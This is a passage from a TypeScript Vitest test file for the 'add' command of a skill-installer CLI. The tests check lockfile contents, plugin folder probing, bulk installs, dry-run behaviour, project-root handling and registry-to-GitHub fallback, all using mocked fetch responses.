    mockDetectInstalledAgents.mockResolvedValue([
      makeAgent({ id: "codex", displayName: "Codex", readsSharedSkills: { global: true, project: true } }),
      makeAgent({ id: "cursor", displayName: "Cursor", readsSharedSkills: { global: true, project: true } }),
    ]);
    mockPrepareGitHubSkillBundle.mockResolvedValue({
      ok: true,
      bundle: { files: { "scripts/a.py": "x" }, executables: [], fileList: ["SKILL.md", "scripts/a.py"], skipped: [], totalBytes: 1 },
    });
    mockWriteAgentFiles.mockImplementation(() => { throw new Error("disk full"); });
    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });
    try {
      await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend", onlySkills: "nextjs" });
    } catch { /* expected */ }
    exitSpy.mockRestore();
    mockWriteAgentFiles.mockReset();

    expect(mockWriteLockfile).not.toHaveBeenCalled();
    expect(mockEnsureLockfile).not.toHaveBeenCalled();
  });

  it("writes lockfile with github source format", async () => {
    setupHappyPath();

    await addCommand("ignored-source", { repo: "anton-abyzov/vskill", plugin: "frontend" });

    expect(mockWriteLockfile).toHaveBeenCalled();
    const lock = mockWriteLockfile.mock.calls[0][0];
    expect(lock.skills.frontend).toBeDefined();
    expect(lock.skills.frontend.source).toBe("github:anton-abyzov/vskill#plugin:frontend");
    expect(lock.skills.frontend.version).toBe("1.0.0");
  });

  it("exits with error for invalid --repo format", async () => {
    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });

    try {
      await addCommand("ignored", { repo: "noslash", plugin: "frontend" });
    } catch { /* expected */ }

    expect(exitSpy).toHaveBeenCalledWith(1);
    exitSpy.mockRestore();
  });

  it("falls back to folder probe when plugin not in marketplace.json", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue("/project");
    mockExistsSync.mockReturnValue(false);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    // Marketplace only has "backend", NOT "unlisted"
    const noUnlistedMarketplace = JSON.stringify({
      name: "vskill",
      version: "1.0.0",
      plugins: [
        { name: "backend", source: "./plugins/backend", version: "1.0.0" },
      ],
    });

    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      // Marketplace manifest — "unlisted" NOT listed
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => noUnlistedMarketplace };
      }
      // Skills directory listing inside the probed folder
      if (url.includes("/contents/plugins/unlisted/skills")) {
        return {
          ok: true,
          json: async () => [{ name: "react", type: "dir" }],
        };
      }
      // Commands directory listing
      if (url.includes("/contents/plugins/unlisted/commands")) {
        return { ok: true, json: async () => [] };
      }
      // Folder probe: plugins/unlisted/ exists as a directory
      if (url.includes("/contents/plugins/unlisted")) {
        return {
          ok: true,
          json: async () => [
            { name: "skills", type: "dir" },
            { name: "commands", type: "dir" },
          ],
        };
      }
      // Raw SKILL.md content
      if (url.includes("/skills/react/SKILL.md")) {
        return { ok: true, text: async () => "# React Skill\nUI library" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;

    await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "unlisted" });

    // Should have installed the skill under the plugin namespace
    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    const skillPaths = writeCalls.filter(([p]) => p.includes("SKILL.md")).map(([p]) => p);
    expect(skillPaths.length).toBe(1);
    expect(skillPaths[0]).toContain("/unlisted/react/SKILL.md");

    // Lockfile should record version 0.0.0 since plugin is not in marketplace
    expect(mockWriteLockfile).toHaveBeenCalled();
    const lock = mockWriteLockfile.mock.calls[0][0];
    expect(lock.skills.unlisted).toBeDefined();
    expect(lock.skills.unlisted.version).toBe("0.0.0");
  });

  it("exits with error when plugin not found in marketplace or as a folder in the repo", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => marketplaceJson };
      }
      return { ok: false };
    }) as unknown as typeof fetch;

    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });

    try {
      await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "nonexistent" });
    } catch { /* expected */ }

    expect(exitSpy).toHaveBeenCalledWith(1);
    exitSpy.mockRestore();
  });

  it("F3: installs from plugins/ folder when repo has no marketplace.json at all", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue("/project");
    mockExistsSync.mockReturnValue(false);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      // No marketplace.json on the default branch
      if (url.includes("marketplace.json")) {
        return { ok: false, status: 404 };
      }
      if (url.includes("/contents/plugins/orphan/skills")) {
        return { ok: true, json: async () => [{ name: "react", type: "dir" }] };
      }
      if (url.includes("/contents/plugins/orphan/commands")) {
        return { ok: true, json: async () => [] };
      }
      // Folder probe: plugins/orphan/ exists as a directory
      if (url.includes("/contents/plugins/orphan")) {
        return { ok: true, json: async () => [{ name: "skills", type: "dir" }] };
      }
      if (url.includes("/skills/react/SKILL.md")) {
        return { ok: true, text: async () => "# React Skill\nUI library" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;

    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });
    try {
      await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "orphan" });
    } catch { /* only thrown while the bug exists */ }
    expect(exitSpy).not.toHaveBeenCalled();
    exitSpy.mockRestore();

    // Skill installed under the plugin namespace
    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    const skillPaths = writeCalls.filter(([p]) => p.includes("SKILL.md")).map(([p]) => p);
    expect(skillPaths.length).toBe(1);
    expect(skillPaths[0]).toContain("/orphan/react/SKILL.md");

    // Security scan still runs on the fetched content
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);

    // Lockfile provenance identical to the marketplace-probe path
    expect(mockWriteLockfile).toHaveBeenCalled();
    const lock = mockWriteLockfile.mock.calls[0][0];
    expect(lock.skills.orphan).toBeDefined();
    expect(lock.skills.orphan.version).toBe("0.0.0");
    expect(lock.skills.orphan.source).toBe("github:anton-abyzov/vskill#plugin:orphan");
  });

  it("F3: errors with a clear message when repo has neither marketplace.json nor plugins/<name>/", async () => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    globalThis.fetch = vi.fn().mockImplementation(async () => ({ ok: false, status: 404 })) as unknown as typeof fetch;

    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });
    try {
      await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "ghost" });
    } catch { /* expected */ }

    expect(exitSpy).toHaveBeenCalledWith(1);
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .flat()
      .join("\n");
    // Message must name BOTH lookup locations, not just marketplace.json
    expect(errorOutput).toContain("plugins/ghost");
    exitSpy.mockRestore();
  });

  it("repo-plugin path honors --no-enable via the enable gate (no claude CLI call)", async () => {
    setupHappyPath();

    await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "frontend", enable: false });

    // No marketplace provenance on repo-plugin lockfile entries → pluginId
    // is null → enable is reported as auto-discovered, never shelled out.
    expect(mockExecFileSync).not.toHaveBeenCalled();
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .flat()
      .join("\n");
    expect(logOutput).toContain("no enable step needed");
  });

  it("repo-plugin path emits per-agent report on --dry-run without invoking claude CLI", async () => {
    setupHappyPath();

    await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "frontend", dryRun: true });

    expect(mockExecFileSync).not.toHaveBeenCalled();
    // 0894: --dry-run writes no skill files and no lockfile on this path.
    expect(mockWriteFileSync).not.toHaveBeenCalled();
    expect(mockWriteLockfile).not.toHaveBeenCalled();
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .flat()
      .join("\n");
    expect(logOutput).toContain("Claude Code (project) — not applicable");
  });

  it("repo-plugin path leaves the default flow unchanged (no enable gate without opt-in)", async () => {
    setupHappyPath();

    await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "frontend" });

    expect(mockExecFileSync).not.toHaveBeenCalled();
    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .flat()
      .join("\n");
    expect(logOutput).not.toContain("no enable step needed");
    expect(logOutput).not.toContain("not applicable");
  });

  it("runs security scan on combined skill content", async () => {
    setupHappyPath();

    await addCommand("ignored", { repo: "anton-abyzov/vskill", plugin: "frontend" });

    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
    const scannedContent = mockRunTier1Scan.mock.calls[0][0] as string;
    // Combined content should include both skills and the command
    expect(scannedContent).toContain("Next.js Skill");
    expect(scannedContent).toContain("React Skill");
    expect(scannedContent).toContain("Scaffold");
  });

  it("avoids double namespace when pluginName matches localSkillsDir basename", async () => {
    // Agent whose localSkillsDir ends in "skills" — same as the plugin name
    const skillsAgent = makeAgent({
      id: "claude-code",
      displayName: "Claude Code",
      localSkillsDir: ".claude/skills",
      globalSkillsDir: "~/.claude/skills",
    });

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([skillsAgent]);
    mockFindProjectRoot.mockReturnValue("/project");
    mockExistsSync.mockReturnValue(false);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    // Marketplace with a plugin literally named "skills"
    const skillsMarketplace = JSON.stringify({
      name: "test-marketplace",
      version: "1.0.0",
      plugins: [
        { name: "skills", source: "./plugins/skills", version: "1.0.0" },
      ],
    });

    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => skillsMarketplace };
      }
      // Skills directory listing inside plugins/skills/skills/
      if (url.includes("/contents/plugins/skills/skills")) {
        return {
          ok: true,
          json: async () => [{ name: "scout", type: "dir" }],
        };
      }
      // Commands directory
      if (url.includes("/contents/plugins/skills/commands")) {
        return { ok: true, json: async () => [] };
      }
      // Raw SKILL.md content
      if (url.includes("/skills/scout/SKILL.md")) {
        return { ok: true, text: async () => "# Scout Skill\nDiscovery tool" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;

    await addCommand("ignored", { repo: "owner/repo", plugin: "skills" });

    // Verify the written paths: should be .claude/skills/scout/SKILL.md
    // NOT .claude/skills/skills/scout/SKILL.md (double namespace bug)
    const writeCalls = mockWriteFileSync.mock.calls as [string, string][];
    const skillPaths = writeCalls.filter(([p]) => p.includes("SKILL.md")).map(([p]) => p);
    expect(skillPaths.length).toBe(1);
    expect(skillPaths[0]).toContain("/skills/scout/SKILL.md");
    expect(skillPaths[0]).not.toContain("/skills/skills/");
  });
});

// ---------------------------------------------------------------------------
// --all flag tests (bulk repo install)
// ---------------------------------------------------------------------------

describe("addCommand with --repo --all flag (bulk install)", () => {
  const originalFetch = globalThis.fetch;

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  const marketplaceJson = JSON.stringify({
    name: "vskill",
    version: "1.0.0",
    plugins: [
      { name: "frontend", source: "./plugins/frontend", description: "Frontend skills", version: "1.0.0" },
      { name: "backend", source: "./plugins/backend", description: "Backend skills", version: "1.0.0" },
      { name: "testing", source: "./plugins/testing", description: "Testing skills", version: "1.0.0" },
    ],
  });

  function setupAllHappyPath() {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue("/project");
    mockExistsSync.mockReturnValue(false);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => marketplaceJson, json: async () => JSON.parse(marketplaceJson) };
      }
      // Skills directory for any plugin
      if (url.includes("/contents/plugins/") && url.includes("/skills")) {
        return {
          ok: true,
          json: async () => [{ name: "skill-one", type: "dir" }],
        };
      }
      // Commands directory
      if (url.includes("/contents/plugins/") && url.includes("/commands")) {
        return { ok: true, json: async () => [] };
      }
      // SKILL.md content
      if (url.includes("/SKILL.md")) {
        return { ok: true, text: async () => "# Test Skill\nDomain expertise" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;
  }

  it("installs all plugins from marketplace when --all is passed", async () => {
    setupAllHappyPath();

    await addCommand(undefined, { repo: "anton-abyzov/vskill", all: true });

    // Should write lockfile entries for all 3 plugins
    expect(mockWriteLockfile).toHaveBeenCalledTimes(3);

    const lockCalls = mockWriteLockfile.mock.calls;
    const pluginNames = lockCalls.map((call) =>
      Object.keys((call[0] as { skills: Record<string, unknown> }).skills).filter(k => ["frontend", "backend", "testing"].includes(k))
    ).flat();
    expect(pluginNames).toContain("frontend");
    expect(pluginNames).toContain("backend");
    expect(pluginNames).toContain("testing");
  });

  it("writes lockfile with github source for each plugin", async () => {
    setupAllHappyPath();

    await addCommand(undefined, { repo: "anton-abyzov/vskill", all: true });

    // Check each call has correct source format
    const allLocks = mockWriteLockfile.mock.calls.map((call) => call[0] as { skills: Record<string, { source: string }> });
    const sources = allLocks.flatMap(lock =>
      Object.entries(lock.skills).map(([name, entry]) => ({ name, source: entry.source }))
    );

    const frontendEntry = sources.find(s => s.name === "frontend");
    expect(frontendEntry?.source).toBe("github:anton-abyzov/vskill#plugin:frontend");
  });

  it("continues installing after one plugin fails", async () => {
    setupAllHappyPath();

    // Make "backend" fail by having its skills dir return empty
    let callCount = 0;
    globalThis.fetch = vi.fn().mockImplementation(async (url: string) => {
      if (url.includes("marketplace.json")) {
        return { ok: true, text: async () => marketplaceJson, json: async () => JSON.parse(marketplaceJson) };
      }
      // Make the second plugin (backend) return no skills
      if (url.includes("/contents/plugins/backend/skills")) {
        return { ok: true, json: async () => [] };
      }
      if (url.includes("/contents/plugins/backend/commands")) {
        return { ok: true, json: async () => [] };
      }
      if (url.includes("/contents/plugins/") && url.includes("/skills")) {
        return {
          ok: true,
          json: async () => [{ name: "skill-one", type: "dir" }],
        };
      }
      if (url.includes("/contents/plugins/") && url.includes("/commands")) {
        return { ok: true, json: async () => [] };
      }
      if (url.includes("/SKILL.md")) {
        return { ok: true, text: async () => "# Test Skill\nContent" };
      }
      return { ok: false };
    }) as unknown as typeof fetch;

    await addCommand(undefined, { repo: "anton-abyzov/vskill", all: true });

    // Should still install frontend and testing (backend fails)
    // lockfile written at least twice (for frontend and testing)
    expect(mockWriteLockfile.mock.calls.length).toBeGreaterThanOrEqual(2);
  });

  it("exits with error when --all used without --repo", async () => {
    const exitSpy = vi.spyOn(process, "exit").mockImplementation(() => { throw new Error("exit"); });

    try {
      await addCommand(undefined, { all: true });
    } catch { /* expected */ }

    expect(exitSpy).toHaveBeenCalledWith(1);
    exitSpy.mockRestore();
  });

  it("does not require source argument when --repo --all is used", async () => {
    setupAllHappyPath();

    // source is undefined — should work fine with --repo --all
    await addCommand(undefined, { repo: "anton-abyzov/vskill", all: true });

    // Should not throw — verify plugins were installed
    expect(mockWriteLockfile).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// Project root consistency — lockfile and skills use the same base dir
// ---------------------------------------------------------------------------

describe("addCommand project root consistency", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("passes project root to ensureLockfile and writeLockfile in discovery flow", async () => {
    const cwd = "/home/user/my-project";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwd);
    mockFindProjectRoot.mockReturnValue(cwd);
    mockDiscoverSkills.mockResolvedValue([
      { name: "skill-a", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    await addCommand("owner/repo", {});

    expect(mockEnsureLockfile).toHaveBeenCalledWith(cwd);
    expect(mockWriteLockfile).toHaveBeenCalledWith(expect.anything(), cwd);

    cwdSpy.mockRestore();
  });

  it("passes project root to ensureLockfile and writeLockfile in single-skill legacy flow", async () => {
    const cwd = "/home/user/my-project";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwd);
    mockFindProjectRoot.mockReturnValue(cwd);

    await addCommand("owner/repo/my-skill", {});

    expect(mockEnsureLockfile).toHaveBeenCalledWith(cwd);
    expect(mockWriteLockfile).toHaveBeenCalledWith(expect.anything(), cwd);

    cwdSpy.mockRestore();
  });

  it("passes project root to ensureLockfile and writeLockfile in registry flow with content", async () => {
    const cwd = "/home/user/my-project";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwd);
    mockFindProjectRoot.mockReturnValue(cwd);
    mockGetSkill.mockResolvedValue({
      name: "my-skill",
      author: "alice",
      version: "1.0.0",
      content: "# My Skill",
      installs: 0,
      updatedAt: "",
    });

    await addCommand("my-skill", {});

    expect(mockEnsureLockfile).toHaveBeenCalledWith(cwd);
    expect(mockWriteLockfile).toHaveBeenCalledWith(expect.anything(), cwd);

    cwdSpy.mockRestore();
  });

  it("canonical installer and lockfile both use same project root in discovery flow", async () => {
    const cwd = "/home/user/deep/project";
    const cwdSpy = vi.spyOn(process, "cwd").mockReturnValue(cwd);
    mockFindProjectRoot.mockReturnValue(cwd);
    mockDiscoverSkills.mockResolvedValue([
      { name: "alpha", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    await addCommand("owner/repo", {});

    expect(mockInstallSymlink).toHaveBeenCalled();
    const installOpts = mockInstallSymlink.mock.calls[0][3];
    expect(installOpts.projectRoot).toBe(cwd);

    expect(mockEnsureLockfile).toHaveBeenCalledWith(cwd);

    cwdSpy.mockRestore();
  });

  it("uses ~/.agents/ for lockfile when global scope is selected", async () => {
    mockHomedir.mockReturnValue("/home/testuser");
    mockFindProjectRoot.mockReturnValue("/home/testuser/my-project");
    mockDiscoverSkills.mockResolvedValue([
      { name: "skill-a", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    await addCommand("owner/repo", { global: true });

    // Lockfile should go to ~/.agents/, not the project root
    expect(mockEnsureLockfile).toHaveBeenCalledWith("/home/testuser/.agents");
    expect(mockWriteLockfile).toHaveBeenCalledWith(expect.anything(), "/home/testuser/.agents");
  });

  it("sets scope field on lockfile entries for global installs", async () => {
    mockHomedir.mockReturnValue("/home/testuser");
    mockFindProjectRoot.mockReturnValue("/home/testuser/my-project");
    mockDiscoverSkills.mockResolvedValue([
      { name: "skill-a", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    await addCommand("owner/repo", { global: true });

    // Check that the lock object passed to writeLockfile has scope: "user"
    const lockArg = mockWriteLockfile.mock.calls[0]?.[0];
    const entry = lockArg?.skills?.["skill-a"];
    expect(entry?.scope).toBe("user");
  });

  it("sets scope field to 'project' for project-scoped installs", async () => {
    const projectRoot = "/home/testuser/my-project";
    mockFindProjectRoot.mockReturnValue(projectRoot);
    mockDiscoverSkills.mockResolvedValue([
      { name: "skill-a", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    await addCommand("owner/repo", {});

    const lockArg = mockWriteLockfile.mock.calls[0]?.[0];
    const entry = lockArg?.skills?.["skill-a"];
    expect(entry?.scope).toBe("project");
  });
});

// ---------------------------------------------------------------------------
// Error handling — installOneGitHubSkill must not silently swallow errors
// ---------------------------------------------------------------------------

describe("addCommand error handling in discovery flow", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue(process.cwd());
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("logs error and marks skill as not installed when canonical installer throws", async () => {
    mockDiscoverSkills.mockResolvedValue([
      { name: "broken", path: "SKILL.md", rawUrl: "https://raw.githubusercontent.com/o/r/main/SKILL.md" },
    ]);

    mockInstallSymlink.mockImplementation(() => {
      throw new Error("EACCES: permission denied");
    });

    await addCommand("owner/repo", {});

    // Error should be logged (not swallowed)
    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("Failed to install");
    expect(errorOutput).toContain("EACCES");

    // Skill should NOT appear in lockfile
    const lockArg = mockWriteLockfile.mock.calls[0]?.[0] as { skills: Record<string, unknown> } | undefined;
    if (lockArg) {
      expect(lockArg.skills).not.toHaveProperty("broken");
    }
  });
});

// ---------------------------------------------------------------------------
// Flat name deprecation — tip message for owner/repo format
// ---------------------------------------------------------------------------

describe("addCommand flat name identifier guidance", () => {
  // 1996: plugin, local and registry installs settle even without review
  // findings; these tests are about copying, so the bundle is inert.
  beforeEach(() => mockBundleFacts.mockReturnValue(INERT_FACTS));
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue(process.cwd());
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("shows format tip when source is a flat name going to registry", async () => {
    mockGetSkill.mockResolvedValue({
      name: "my-skill",
      author: "alice",
      version: "1.0.0",
      content: "# My Skill",
      installs: 0,
      updatedAt: "",
    });

    await addCommand("my-skill", {});

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(logOutput).toContain("owner/repo");
  });

  it("shows resolution hint when registry falls back to GitHub", async () => {
    mockGetSkill.mockResolvedValue({
      name: "remotion-dev-skills-remotion",
      author: "remotion-dev",
      content: undefined,
      repoUrl: "https://github.com/remotion-dev/skills",
      installs: 0,
      updatedAt: "",
    });

    mockDiscoverSkills.mockResolvedValue([
      { name: "remotion", path: "skills/remotion/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/remotion/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Remotion skill",
    }) as unknown as typeof fetch;

    await addCommand("remotion-dev-skills-remotion", {});

    const logOutput = (console.log as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    // Should suggest the owner/repo format (no longer 3-part)
    expect(logOutput).toContain("vskill install remotion-dev/skills");
  });
});

// ---------------------------------------------------------------------------
// Registry → GitHub fallback: auto-select matching skill (_targetSkill)
// ---------------------------------------------------------------------------

describe("addCommand registry fallback auto-selects matching skill", () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    mockCheckInstallSafety.mockResolvedValue({ blocked: false, rejected: false });
    mockCheckPlatformSecurity.mockResolvedValue(PLATFORM_PASS);
    mockRunTier1Scan.mockReturnValue(makeScanResult());
    mockDetectInstalledAgents.mockResolvedValue([makeAgent()]);
    mockFindProjectRoot.mockReturnValue(process.cwd());
    // Reset canonical installer (earlier test overrides with throwing impl)
    mockInstallSymlink.mockReturnValue([]);
    mockInstallCopy.mockReturnValue([]);
    mockEnsureLockfile.mockReturnValue({
      version: 1,
      agents: [],
      skills: {},
      createdAt: "2026-01-01T00:00:00.000Z",
      updatedAt: "2026-01-01T00:00:00.000Z",
    });
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it("auto-selects matching skill from multi-skill repo (installs 1, not all)", async () => {
    mockGetSkill.mockResolvedValue({
      name: "excalidraw-diagram-generator",
      author: "github",
      content: undefined,
      repoUrl: "https://github.com/github/awesome-copilot",
      installs: 100,
      updatedAt: "2026-02-20T00:00:00Z",
    });

    mockDiscoverSkills.mockResolvedValue([
      { name: "code-review", path: "skills/code-review/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/awesome-copilot/main/skills/code-review/SKILL.md" },
      { name: "excalidraw-diagram-generator", path: "skills/excalidraw-diagram-generator/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/awesome-copilot/main/skills/excalidraw-diagram-generator/SKILL.md" },
      { name: "unit-test-writer", path: "skills/unit-test-writer/SKILL.md", rawUrl: "https://raw.githubusercontent.com/github/awesome-copilot/main/skills/unit-test-writer/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Excalidraw Diagram Generator",
    }) as unknown as typeof fetch;

    await addCommand("excalidraw-diagram-generator", {});

    // Should only install 1 skill, not all 3
    expect(mockRunTier1Scan).toHaveBeenCalledTimes(1);
    const lockArg = mockWriteLockfile.mock.calls[0][0];
    expect(Object.keys(lockArg.skills)).toHaveLength(1);
    expect(lockArg.skills).toHaveProperty("excalidraw-diagram-generator");
    expect(lockArg.skills).not.toHaveProperty("code-review");
    expect(lockArg.skills).not.toHaveProperty("unit-test-writer");
  });

  it("aborts in non-TTY when registry name does not match any discovered skill", async () => {
    mockGetSkill.mockResolvedValue({
      name: "remotion-dev-skills-captions",
      author: "remotion-dev",
      content: undefined,
      repoUrl: "https://github.com/remotion-dev/skills",
      installs: 0,
      updatedAt: "2026-02-20T00:00:00Z",
    });

    // No folder has the name the registry gives
    mockDiscoverSkills.mockResolvedValue([
      { name: "remotion", path: "skills/remotion/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/remotion/SKILL.md" },
      { name: "video-editor", path: "skills/video-editor/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/video-editor/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    const mockExit = vi.spyOn(process, "exit").mockImplementation(() => {
      throw new Error("process.exit");
    });

    // Non-TTY + no match → should abort, not install all
    await expect(
      addCommand("remotion-dev-skills-captions", {}),
    ).rejects.toThrow("process.exit");

    const errorOutput = (console.error as ReturnType<typeof vi.fn>).mock.calls
      .map((c: unknown[]) => String(c[0]))
      .join("\n");
    expect(errorOutput).toContain("not found among 2 skills");
    expect(errorOutput).toContain("remotion, video-editor");

    mockExit.mockRestore();
  });

  it("accepts the older owner-repo-name registry slug", async () => {
    mockGetSkill.mockResolvedValue({
      name: "remotion-dev-skills-remotion",
      author: "remotion-dev",
      content: undefined,
      repoUrl: "https://github.com/remotion-dev/skills",
      installs: 0,
      updatedAt: "2026-02-20T00:00:00Z",
    });

    mockDiscoverSkills.mockResolvedValue([
      { name: "remotion", path: "skills/remotion/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/remotion/SKILL.md" },
      { name: "video-editor", path: "skills/video-editor/SKILL.md", rawUrl: "https://raw.githubusercontent.com/remotion-dev/skills/main/skills/video-editor/SKILL.md" },
    ]);

    globalThis.fetch = vi.fn().mockResolvedValue({
      ok: true,
      text: async () => "# Skill content",
    }) as unknown as typeof fetch;

    await addCommand("remotion-dev-skills-remotion", {});
    expect(Object.keys(mockWriteLockfile.mock.calls[0][0].skills)).toEqual(["remotion"]);
  });

  it("auto-selects with case-insensitive match (registry slug vs directory name)", async () => {
    mockGetSkill.mockResolvedValue({
      name: "code-review",
      author: "github",
      content: undefined,
      repoUrl: "https://github.com/github/copilot-skills",
      installs: 50,
